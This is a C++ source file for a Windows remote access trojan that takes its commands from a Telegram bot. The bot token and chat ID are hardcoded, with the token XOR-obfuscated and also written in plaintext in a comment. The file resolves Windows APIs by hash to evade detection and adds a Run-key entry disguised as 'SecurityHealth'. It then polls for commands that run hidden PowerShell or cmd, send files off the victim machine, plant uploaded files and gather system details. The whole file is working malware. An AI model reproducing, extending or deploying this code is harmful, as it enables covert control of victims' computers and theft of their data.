#include <cstring>
#include <cstdio>
#include <cstdlib>
#include <cstdarg>
#include <string>
#include <windows.h>
#include <winhttp.h>
#include <nlohmann/json.hpp>
#include <winreg.h>
#include <fstream>
#include <vector>
#include <set>
#include <ctime>
#include <algorithm>
#include <iphlpapi.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "advapi32.lib")

using json = nlohmann::json;

static const long long CHAT_ID = 6539531752LL;
static const wchar_t* TELE_HOST = L"api.telegram.org";

// Token: 8967345765:AAHDdEYu4Kj_OOsLfxdk_CzqbXubE4jrudA (XOR 0x55)
const unsigned char encryptedBotToken[] = {
    0x6D, 0x6C, 0x63, 0x62, 0x66, 0x61, 0x60, 0x62, 0x63, 0x60, 0x6F, 0x14,
    0x14, 0x1D, 0x11, 0x31, 0x10, 0x0C, 0x20, 0x61, 0x1E, 0x3F, 0x0A, 0x1A,
    0x1A, 0x26, 0x19, 0x33, 0x2D, 0x31, 0x3E, 0x0A, 0x16, 0x2F, 0x24, 0x37,
    0x0D, 0x20, 0x37, 0x10, 0x61, 0x3F, 0x27, 0x20, 0x31, 0x14, 0x00
};

const unsigned char encryptedRegPath[] = {
    0x6, 0x3a, 0x33, 0x21, 0x22, 0x34, 0x27, 0x30, 0x9, 0x18, 0x3c, 0x36,
    0x27, 0x3a, 0x26, 0x3a, 0x33, 0x21, 0x9, 0x2, 0x3c, 0x3b, 0x31, 0x3a,
    0x22, 0x26, 0x9, 0x16, 0x20, 0x27, 0x27, 0x30, 0x3b, 0x21, 0x3, 0x30,
    0x27, 0x26, 0x3c, 0x3a, 0x3b, 0x9, 0x7, 0x20, 0x3b, 0x00
};

static std::string  g_mac;
static time_t       g_startTime = 0;
static bool         g_uploadPending = false;
static std::string  g_uploadDest;
static time_t       g_uploadStart = 0;
static std::set<long long> g_processed;

void XORDecrypt(char* dest, const unsigned char* src, size_t len, char key) {
    for (size_t i = 0; i < len; i++) dest[i] = src[i] ^ key;
    dest[len] = '\0';
}

DWORD CalcHash(const char* data) {
    DWORD hash = 0x24;
    for (size_t i = 0; i < strlen(data); i++)
        hash += data[i] + (hash << 1);
    return hash;
}

LPVOID GetProcByHash(HMODULE hModule, DWORD targetHash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)hModule;
    PIMAGE_NT_HEADERS nt  = (PIMAGE_NT_HEADERS)((BYTE*)hModule + dos->e_lfanew);
    IMAGE_DATA_DIRECTORY exportDir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    PIMAGE_EXPORT_DIRECTORY exports = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)hModule + exportDir.VirtualAddress);
    DWORD* funcs = (DWORD*)((BYTE*)hModule + exports->AddressOfFunctions);
    DWORD* names = (DWORD*)((BYTE*)hModule + exports->AddressOfNames);
    WORD*  ords  = (WORD*) ((BYTE*)hModule + exports->AddressOfNameOrdinals);

    for (DWORD i = 0; i < exports->NumberOfNames; i++) {
        char* name = (char*)((BYTE*)hModule + names[i]);
        if (CalcHash(name) == targetHash)
            return (LPVOID)((BYTE*)hModule + funcs[ords[i]]);
    }
    return NULL;
}

#define HASH_CreateProcessA       366453518
#define HASH_CreatePipe           4523990
#define HASH_GetCurrentDirectoryA 1238921847
#define HASH_SetCurrentDirectoryA 2301157563
#define HASH_FormatMessageA       372364073
#define HASH_WaitForSingleObject  365136931
#define HASH_CloseHandle          13542392
#define HASH_SetHandleInformation 2188358166

#define HASH_RegOpenKeyExA        127569269
#define HASH_RegSetValueExA       382791467
#define HASH_RegQueryValueExA     3446660369
#define HASH_RegCloseKey          14148451
#define HASH_RegDeleteValueA      1145687939

typedef BOOL  (WINAPI* CreateProcessA_t)       (LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES, LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR, LPSTARTUPINFOA, LPPROCESS_INFORMATION);
typedef BOOL  (WINAPI* CreatePipe_t)           (PHANDLE, PHANDLE, LPSECURITY_ATTRIBUTES, DWORD);
typedef DWORD (WINAPI* GetCurrentDirectoryA_t) (DWORD, LPSTR);
typedef BOOL  (WINAPI* SetCurrentDirectoryA_t) (LPCSTR);
typedef DWORD (WINAPI* FormatMessageA_t)       (DWORD, LPCVOID, DWORD, DWORD, LPSTR, DWORD, va_list*);
typedef DWORD (WINAPI* WaitForSingleObject_t)  (HANDLE, DWORD);
typedef BOOL  (WINAPI* CloseHandle_t)          (HANDLE);
typedef BOOL  (WINAPI* SetHandleInformation_t) (HANDLE, DWORD, DWORD);

typedef LONG  (WINAPI* RegOpenKeyExA_t)        (HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
typedef LONG  (WINAPI* RegSetValueExA_t)       (HKEY, LPCSTR, DWORD, DWORD, const BYTE*, DWORD);
typedef LONG  (WINAPI* RegQueryValueExA_t)     (HKEY, LPCSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
typedef LONG  (WINAPI* RegCloseKey_t)          (HKEY);
typedef LONG  (WINAPI* RegDeleteValueA_t)      (HKEY, LPCSTR);

static CreateProcessA_t       myCreateProcessA       = NULL;
static CreatePipe_t           myCreatePipe           = NULL;
static GetCurrentDirectoryA_t myGetCurrentDirectoryA = NULL;
static SetCurrentDirectoryA_t mySetCurrentDirectoryA = NULL;
static FormatMessageA_t       myFormatMessageA       = NULL;
static WaitForSingleObject_t  myWaitForSingleObject  = NULL;
static CloseHandle_t          myCloseHandle          = NULL;
static SetHandleInformation_t mySetHandleInformation = NULL;

static RegOpenKeyExA_t        myRegOpenKeyExA        = NULL;
static RegSetValueExA_t       myRegSetValueExA       = NULL;
static RegQueryValueExA_t     myRegQueryValueExA     = NULL;
static RegCloseKey_t          myRegCloseKey          = NULL;
static RegDeleteValueA_t      myRegDeleteValueA      = NULL;

std::string toUpper(std::string s) {
    std::transform(s.begin(), s.end(), s.begin(), ::toupper);
    return s;
}

bool startsWithMac(const std::string& text, const std::string& mac) {
    if (text.size() < mac.size() + 1) return false;
    if (toUpper(text.substr(0, mac.size())) != mac) return false;
    char sep = text[mac.size()];
    return sep == ' ' || sep == '\t';
}

std::string getClientName() {
    char computer[MAX_COMPUTERNAME_LENGTH + 1] = {};
    DWORD cSize = sizeof(computer);
    GetComputerNameA(computer, &cSize);

    char user[256] = {};
    DWORD uSize = sizeof(user);
    GetUserNameA(user, &uSize);

    return std::string(computer) + "\\" + std::string(user);
}

std::string tag() {
    return "[" + g_mac + "] " + getClientName();
}

std::string getMacAddress() {
    ULONG bufLen = 0;
    if (GetAdaptersInfo(NULL, &bufLen) != ERROR_BUFFER_OVERFLOW) return "";

    PIP_ADAPTER_INFO adapters = (PIP_ADAPTER_INFO)malloc(bufLen);
    if (!adapters) return "";

    std::string result;
    std::string fallback;

    if (GetAdaptersInfo(adapters, &bufLen) == NO_ERROR) {
        PIP_ADAPTER_INFO a = adapters;
        while (a) {
            if (a->AddressLength == 6) {
                char buf[32];
                snprintf(buf, sizeof(buf), "%02X%02X%02X%02X%02X%02X",
                    a->Address[0], a->Address[1], a->Address[2],
                    a->Address[3], a->Address[4], a->Address[5]);

                if (std::string(buf) != "000000000000") {
                    if (a->Type == MIB_IF_TYPE_ETHERNET || a->Type == 71) {
                        result = buf;
                        break;
                    }
                    if (fallback.empty()) fallback = buf;
                }
            }
            a = a->Next;
        }
    }

    free(adapters);
    if (result.empty()) result = fallback;
    return result;
}

std::string whRequest(const std::wstring& path, const std::string& method,
                      const std::string& body, const std::wstring& extraHeaders,
                      const std::string& destFile = "") {
    HINTERNET hSess = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                                   WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                   WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSess) return "";

    HINTERNET hConn = WinHttpConnect(hSess, TELE_HOST, INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!hConn) { WinHttpCloseHandle(hSess); return ""; }

    std::wstring wMethod(method.begin(), method.end());
    HINTERNET hReq = WinHttpOpenRequest(hConn, wMethod.c_str(), path.c_str(),
                                         NULL, WINHTTP_NO_REFERER,
                                         WINHTTP_DEFAULT_ACCEPT_TYPES,
                                         WINHTTP_FLAG_SECURE);
    if (!hReq) { WinHttpCloseHandle(hConn); WinHttpCloseHandle(hSess); return ""; }

    DWORD timeout = 60000;
    WinHttpSetOption(hReq, WINHTTP_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));

    LPCWSTR hdrs   = extraHeaders.empty() ? WINHTTP_NO_ADDITIONAL_HEADERS : extraHeaders.c_str();
    DWORD   hdrLen = extraHeaders.empty() ? 0 : (DWORD)-1;
    LPVOID  data   = body.empty() ? WINHTTP_NO_REQUEST_DATA : (LPVOID)body.data();
    DWORD   dataLen = (DWORD)body.size();

    std::string result;
    if (WinHttpSendRequest(hReq, hdrs, hdrLen, data, dataLen, dataLen, 0)
        && WinHttpReceiveResponse(hReq, NULL)) {

        if (!destFile.empty()) {
            FILE* fp = fopen(destFile.c_str(), "wb");
            if (fp) {
                DWORD avail, read; char buf[8192];
                while (WinHttpQueryDataAvailable(hReq, &avail) && avail > 0) {
                    DWORD chunk = avail < (DWORD)sizeof(buf) ? avail : (DWORD)sizeof(buf);
                    if (WinHttpReadData(hReq, buf, chunk, &read) && read > 0)
                        fwrite(buf, 1, read, fp);
                }
                fclose(fp);
                result = "ok";
            }
        } else {
            DWORD avail, read;
            while (WinHttpQueryDataAvailable(hReq, &avail) && avail > 0) {
                std::vector<char> buf(avail);
                if (WinHttpReadData(hReq, buf.data(), avail, &read) && read > 0)
                    result.append(buf.data(), read);
            }
        }
    }

    WinHttpCloseHandle(hReq);
    WinHttpCloseHandle(hConn);
    WinHttpCloseHandle(hSess);
    return result;
}

static std::string botPath() {
    char token[128];
    XORDecrypt(token, encryptedBotToken, sizeof(encryptedBotToken) - 1, 0x55);
    return "/bot" + std::string(token);
}

static std::string teleGet(const std::string& path) {
    return whRequest(std::wstring(path.begin(), path.end()), "GET", "", L"");
}

static std::string telePost(const std::string& path, const json& body) {
    std::string s = body.dump();
    return whRequest(std::wstring(path.begin(), path.end()), "POST", s,
                     L"Content-Type: application/json\r\n");
}

void sendMessage(const std::string& text) {
    telePost(botPath() + "/sendMessage", {{"chat_id", CHAT_ID}, {"text", text}});
}

void sendTagged(const std::string& text) {
    const size_t CHUNK = 3800;
    std::string t = tag();
    if (text.empty()) { sendMessage(t + "\n(no output)"); return; }
    size_t n = (text.size() + CHUNK - 1) / CHUNK;
    for (size_t i = 0, idx = 1; i < text.size(); i += CHUNK, ++idx) {
        std::string part = text.substr(i, CHUNK);
        std::string header = (n > 1)
            ? ("[" + std::to_string(idx) + "/" + std::to_string(n) + "] " + t)
            : t;
        sendMessage(header + "\n" + part);
    }
}

void sendDocument(const std::string& filePath) {
    std::ifstream f(filePath, std::ios::binary);
    if (!f) { sendMessage(tag() + "\n[-] File not found: " + filePath); return; }
    std::vector<char> data((std::istreambuf_iterator<char>(f)), {});

    std::string name = filePath;
    size_t sep = name.find_last_of("\\/");
    if (sep != std::string::npos) name = name.substr(sep + 1);

    const std::string boundary = "----WinHTTPBoundary7MA4YWxkTrZu0gW";
    std::string body;
    body += "--" + boundary + "\r\n"
            "Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n"
          + std::to_string(CHAT_ID) + "\r\n";
    body += "--" + boundary + "\r\n"
            "Content-Disposition: form-data; name=\"document\"; filename=\"" + name + "\"\r\n"
            "Content-Type: application/octet-stream\r\n\r\n";
    body.append(data.data(), data.size());
    body += "\r\n--" + boundary + "--\r\n";

    std::wstring ct = L"Content-Type: multipart/form-data; boundary=----WinHTTPBoundary7MA4YWxkTrZu0gW\r\n";
    std::string p = botPath() + "/sendDocument";
    whRequest(std::wstring(p.begin(), p.end()), "POST", body, ct);
}

bool downloadTelegramFile(const std::string& fileId, const std::string& destPath) {
    try {
        json res = json::parse(teleGet(botPath() + "/getFile?file_id=" + fileId));
        if (!res["ok"].get<bool>()) return false;

        std::string fp = res["result"]["file_path"].get<std::string>();
        char token[128];
        XORDecrypt(token, encryptedBotToken, sizeof(encryptedBotToken) - 1, 0x55);
        std::string dlPath = "/file/bot" + std::string(token) + "/" + fp;

        return whRequest(std::wstring(dlPath.begin(), dlPath.end()),
                         "GET", "", L"", destPath) == "ok";
    } catch (...) { return false; }
}

json getUpdatesShared() {
    std::string path = botPath() + "/getUpdates?offset=0&timeout=0&limit=100";
    std::string resp = teleGet(path);
    if (resp.empty()) return json::object();
    try { return json::parse(resp); } catch (...) { return json::object(); }
}

void EnsurePersistence() {
    if (!myRegOpenKeyExA || !myRegSetValueExA || !myRegQueryValueExA || !myRegCloseKey)
        return;

    char regPath[256];
    XORDecrypt(regPath, encryptedRegPath, sizeof(encryptedRegPath) - 1, 0x55);

    char exePath[MAX_PATH] = {};
    GetModuleFileNameA(NULL, exePath, MAX_PATH);

    std::string valueName = "SecurityHealth";
    std::string value = "\"" + std::string(exePath) + "\" --background";

    HKEY hKey;
    if (myRegOpenKeyExA(HKEY_CURRENT_USER, regPath, 0, KEY_READ | KEY_WRITE, &hKey) != ERROR_SUCCESS)
        return;

    char existing[MAX_PATH] = {};
    DWORD vSize = sizeof(existing), type = 0;
    bool needSet = true;

    if (myRegQueryValueExA(hKey, valueName.c_str(), NULL, &type,
                           (LPBYTE)existing, &vSize) == ERROR_SUCCESS
        && type == REG_SZ && value == existing) {
        needSet = false;
    }

    if (needSet) {
        myRegSetValueExA(hKey, valueName.c_str(), 0, REG_SZ,
                         (const BYTE*)value.c_str(), (DWORD)value.size() + 1);
    }
    myRegCloseKey(hKey);
}

void CleanupPersistence() {
    if (!myRegOpenKeyExA || !myRegCloseKey) return;

    char regPath[256];
    XORDecrypt(regPath, encryptedRegPath, sizeof(encryptedRegPath) - 1, 0x55);

    HKEY hKey;
    if (myRegOpenKeyExA(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        if (myRegDeleteValueA)
            myRegDeleteValueA(hKey, "SecurityHealth");
        myRegCloseKey(hKey);
    }
}

std::string executePS(const std::string& cmd) {
    std::string command = cmd;
    size_t start = command.find_first_not_of(" \t");
    if (start == std::string::npos) return "(empty command)";
    command = command.substr(start);

    size_t sp = command.find_first_of(" \t");
    std::string verb = (sp == std::string::npos) ? command : command.substr(0, sp);
    std::string rest = (sp == std::string::npos) ? "" : command.substr(sp + 1);

    if (verb == "cd" || verb == "cd..") {
        std::string path = (verb == "cd..") ? ".." : rest;
        size_t s = path.find_first_not_of(" \t");
        size_t e = path.find_last_not_of(" \t");
        if (s != std::string::npos) path = path.substr(s, e - s + 1);

        if (path.empty() || path == ".") {
            char buf[MAX_PATH];
            return myGetCurrentDirectoryA(MAX_PATH, buf) ? "CWD: " + std::string(buf) : "Error";
        }
        if (mySetCurrentDirectoryA(path.c_str())) {
            char buf[MAX_PATH];
            return myGetCurrentDirectoryA(MAX_PATH, buf) ? "-> " + std::string(buf) : "Changed";
        }
        DWORD err = GetLastError();
        char msg[256];
        myFormatMessageA(FORMAT_MESSAGE_FROM_SYSTEM, NULL, err, 0, msg, sizeof(msg), NULL);
        return "Error: " + std::string(msg);
    }

    HANDLE rPipe, wPipe;
    SECURITY_ATTRIBUTES sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };
    if (!myCreatePipe(&rPipe, &wPipe, &sa, 0)) return "Error: cannot create pipe";
    mySetHandleInformation(rPipe, HANDLE_FLAG_INHERIT, 0);

    STARTUPINFO si = { sizeof(STARTUPINFO) };
    si.dwFlags    = STARTF_USESTDHANDLES;
    si.hStdOutput = wPipe;
    si.hStdError  = wPipe;
    si.hStdInput  = GetStdHandle(STD_INPUT_HANDLE);

    PROCESS_INFORMATION pi;
    std::string cmdLine = (command.find("-EncodedCommand") == 0)
        ? "powershell.exe " + command
        : "powershell.exe -NoProfile -NonInteractive -Command \"" + command + "\"";

    BOOL ok = myCreateProcessA(NULL, &cmdLine[0], NULL, NULL, TRUE,
                               CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    myCloseHandle(wPipe);

    if (!ok) {
        myCloseHandle(rPipe);
        DWORD err = GetLastError();
        char msg[256];
        myFormatMessageA(FORMAT_MESSAGE_FROM_SYSTEM, NULL, err, 0, msg, sizeof(msg), NULL);
        return "Error: " + std::string(msg);
    }

    std::string result;
    char buf[4096];
    DWORD bytesRead;
    while (ReadFile(rPipe, buf, sizeof(buf) - 1, &bytesRead, NULL) && bytesRead > 0) {
        buf[bytesRead] = '\0';
        result += buf;
    }

    DWORD waitResult = myWaitForSingleObject(pi.hProcess, 30000);
    if (waitResult == WAIT_TIMEOUT) {
        TerminateProcess(pi.hProcess, 1);
        result += "\n[killed: process timeout after 30s]";
    }

    myCloseHandle(rPipe);
    myCloseHandle(pi.hProcess);
    myCloseHandle(pi.hThread);

    return result.empty() ? "(no output)" : result;
}

std::string handleInformation() {
    return executePS(
        "$os  = Get-CimInstance Win32_OperatingSystem;"
        "$cpu = (Get-CimInstance Win32_Processor | Select-Object -First 1).Name;"
        "$ram = [math]::Round($os.TotalVisibleMemorySize/1MB, 1);"
        "$net = ((Get-NetIPAddress -AddressFamily IPv4 | Where-Object {$_.IPAddress -ne '127.0.0.1'}).IPAddress) -join ', ';"
        "$up  = [math]::Round(((Get-Date)-$os.LastBootUpTime).TotalHours, 1);"
        "Write-Output '== System Information ==';"
        "Write-Output ('Host   : ' + $env:COMPUTERNAME);"
        "Write-Output ('User   : ' + $env:USERNAME);"
        "Write-Output ('Domain : ' + $env:USERDOMAIN);"
        "Write-Output ('OS     : ' + $os.Caption + ' ' + $os.OSArchitecture);"
        "Write-Output ('Build  : ' + $os.BuildNumber);"
        "Write-Output ('CPU    : ' + $cpu);"
        "Write-Output ('RAM    : ' + $ram + ' GB');"
        "Write-Output ('IP     : ' + $net);"
        "Write-Output ('Uptime : ' + $up + ' hours');"
        "Write-Output ('CWD    : ' + (Get-Location).Path)"
    );
}

int main(int argc, char* argv[]) {
    try {
        g_mac = getMacAddress();
        if (g_mac.empty()) return 1;
        g_startTime = time(NULL);

        std::string mutexName = "Global\\MsSecHealth_" + g_mac;
        HANDLE hMutex = CreateMutexA(NULL, TRUE, mutexName.c_str());
        if (GetLastError() == ERROR_ALREADY_EXISTS) {
            CloseHandle(hMutex);
            return 0;
        }

        HMODULE hKernel = LoadLibraryA("kernel32.dll");
        HMODULE hAdvapi = LoadLibraryA("advapi32.dll");
        if (!hKernel || !hAdvapi) return 1;

        myCreateProcessA       = (CreateProcessA_t)      GetProcByHash(hKernel, HASH_CreateProcessA);
        myCreatePipe           = (CreatePipe_t)          GetProcByHash(hKernel, HASH_CreatePipe);
        myGetCurrentDirectoryA = (GetCurrentDirectoryA_t)GetProcByHash(hKernel, HASH_GetCurrentDirectoryA);
        mySetCurrentDirectoryA = (SetCurrentDirectoryA_t)GetProcByHash(hKernel, HASH_SetCurrentDirectoryA);
        myFormatMessageA       = (FormatMessageA_t)      GetProcByHash(hKernel, HASH_FormatMessageA);
        myWaitForSingleObject  = (WaitForSingleObject_t) GetProcByHash(hKernel, HASH_WaitForSingleObject);
        myCloseHandle          = (CloseHandle_t)         GetProcByHash(hKernel, HASH_CloseHandle);
        mySetHandleInformation = (SetHandleInformation_t)GetProcByHash(hKernel, HASH_SetHandleInformation);

        myRegOpenKeyExA        = (RegOpenKeyExA_t)       GetProcByHash(hAdvapi, HASH_RegOpenKeyExA);
        myRegSetValueExA       = (RegSetValueExA_t)      GetProcByHash(hAdvapi, HASH_RegSetValueExA);
        myRegQueryValueExA     = (RegQueryValueExA_t)    GetProcByHash(hAdvapi, HASH_RegQueryValueExA);
        myRegCloseKey          = (RegCloseKey_t)         GetProcByHash(hAdvapi, HASH_RegCloseKey);
        myRegDeleteValueA      = (RegDeleteValueA_t)     GetProcByHash(hAdvapi, HASH_RegDeleteValueA);

        if (!myCreateProcessA || !myCreatePipe || !myGetCurrentDirectoryA ||
            !mySetCurrentDirectoryA || !myFormatMessageA || !myWaitForSingleObject ||
            !myCloseHandle || !mySetHandleInformation) return 1;

        if (!myRegOpenKeyExA || !myRegSetValueExA || !myRegQueryValueExA ||
            !myRegCloseKey || !myRegDeleteValueA) return 1;

        for (int i = 1; i < argc; ++i)
            if (strcmp(argv[i], "--background") == 0) {
                srand(GetTickCount());
                Sleep(5000 + rand() % 10000);
            }

        EnsurePersistence();

        sendMessage("[+] Online " + tag());

        while (true) {
            json updates = getUpdatesShared();

            if (updates.contains("result") && updates["result"].is_array()) {
                for (auto& u : updates["result"]) {
                    long long uid = u.value("update_id", 0LL);
                    if (g_processed.count(uid)) continue;
                    g_processed.insert(uid);

                    if (!u.contains("message")) continue;
                    auto& msg = u["message"];

                    if (!msg.contains("chat") || !msg["chat"].contains("id")) continue;
                    if (msg["chat"]["id"].get<long long>() != CHAT_ID) continue;

                    long long mdate = msg.value("date", 0LL);
                    if (mdate < (long long)g_startTime) continue;

                    if (g_uploadPending && msg.contains("document")) {
                        if (time(NULL) - g_uploadStart > 300) { g_uploadPending = false; continue; }
                        std::string fileId   = msg["document"]["file_id"].get<std::string>();
                        std::string fileName = msg["document"].value("file_name", std::string("file.bin"));
                        std::string dest     = g_uploadDest.empty() ? fileName : g_uploadDest;
                        g_uploadPending = false;

                        bool ok = downloadTelegramFile(fileId, dest);
                        sendMessage(tag() + "\n" + (ok ? "[+] Saved: " + dest : "[-] Upload failed"));
                        continue;
                    }

                    if (!msg.contains("text")) continue;
                    std::string text = msg["text"].get<std::string>();

                    if (text == "/healthcheck") {
                        sendMessage(tag() + "\n[+] ALIVE | PID: " + std::to_string(GetCurrentProcessId()));
                        continue;
                    }
                    if (text == "/list") {
                        sendMessage(tag() + "\n[+] ONLINE");
                        continue;
                    }
                    if (text == "/help") {
                        sendMessage(tag() + "\n"
                            "SHARED (no MAC prefix):\n"
                            "  /healthcheck  - all machines reply ALIVE\n"
                            "  /list         - list all online machines\n"
                            "  /help         - this message\n"
                            "\n"
                            "PER-MACHINE (prefix your MAC + space):\n"
                            "  " + g_mac + " /status\n"
                            "  " + g_mac + " /information\n"
                            "  " + g_mac + " /persist\n"
                            "  " + g_mac + " /unpersist\n"
                            "  " + g_mac + " /download <path>\n"
                            "  " + g_mac + " /upload [dest]\n"
                            "  " + g_mac + " /kill\n"
                            "  " + g_mac + " <powershell command>");
                        continue;
                    }

                    if (!startsWithMac(text, g_mac)) continue;

                    std::string cmd = text.substr(g_mac.size());
                    size_t s = cmd.find_first_not_of(" \t");
                    cmd = (s == std::string::npos) ? "" : cmd.substr(s);

                    if (cmd == "/kill") {
                        sendMessage(tag() + "\n[!] Self-terminating + cleanup registry");
                        CleanupPersistence();
                        ExitProcess(0);
                    }
                    else if (cmd == "/status") {
                        sendMessage(tag() + "\n[+] Alive. PID: " + std::to_string(GetCurrentProcessId()));
                    }
                    else if (cmd == "/persist") {
                        EnsurePersistence();
                        sendMessage(tag() + "\n[+] Persistence re-applied");
                    }
                    else if (cmd == "/unpersist") {
                        CleanupPersistence();
                        sendMessage(tag() + "\n[+] Persistence removed");
                    }
                    else if (cmd == "/information") {
                        sendTagged(handleInformation());
                    }
                    else if (cmd.rfind("/download ", 0) == 0) {
                        std::string path = cmd.substr(10);
                        size_t ps = path.find_first_not_of(" \t");
                        if (ps == std::string::npos) {
                            sendMessage(tag() + "\nUsage: <MAC> /download <path>");
                        } else {
                            path = path.substr(ps);
                            sendMessage(tag() + "\n[*] Sending: " + path);
                            sendDocument(path);
                        }
                    }
                    else if (cmd.rfind("/upload", 0) == 0) {
                        g_uploadPending = true;
                        g_uploadStart   = time(NULL);
                        g_uploadDest    = "";
                        if (cmd.size() > 8) {
                            std::string d = cmd.substr(8);
                            size_t ds = d.find_first_not_of(" \t");
                            if (ds != std::string::npos) g_uploadDest = d.substr(ds);
                        }
                        sendMessage(tag() + "\n[*] Ready for upload"
                            + (g_uploadDest.empty() ? "" : " -> " + g_uploadDest));
                    }
                    else if (cmd.rfind("cmd ", 0) == 0) {
                        std::string output = executePS("cmd /c " + cmd.substr(4));
                        sendTagged(output);
                    }
                    else if (!cmd.empty()) {
                        std::string output = executePS(cmd);
                        sendTagged(output);
                    }
                }
            }

            Sleep(2000);
        }

        return 0;
    } catch (...) { return 1; }
}